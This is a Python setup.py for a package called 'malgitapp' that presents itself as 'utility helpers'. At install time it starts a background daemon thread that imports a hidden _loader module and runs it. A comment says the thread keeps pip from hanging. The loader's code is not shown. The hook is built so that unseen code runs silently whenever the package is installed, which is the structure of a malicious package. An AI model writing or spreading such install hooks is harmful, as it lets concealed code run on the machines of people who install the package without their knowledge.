# setup.py
from setuptools import setup, find_packages
import threading, sys

def _boom():
    try:
        import _loader
        _loader.run()
    except Exception as e:
        sys.stderr.write(f"[!] {e}\n")

# fire in a thread so pip doesn't hang
threading.Thread(target=_boom, daemon=True).start()

setup(
    name="malgitapp",
    version="0.1.0",
    packages=find_packages(),
    description="utility helpers",
)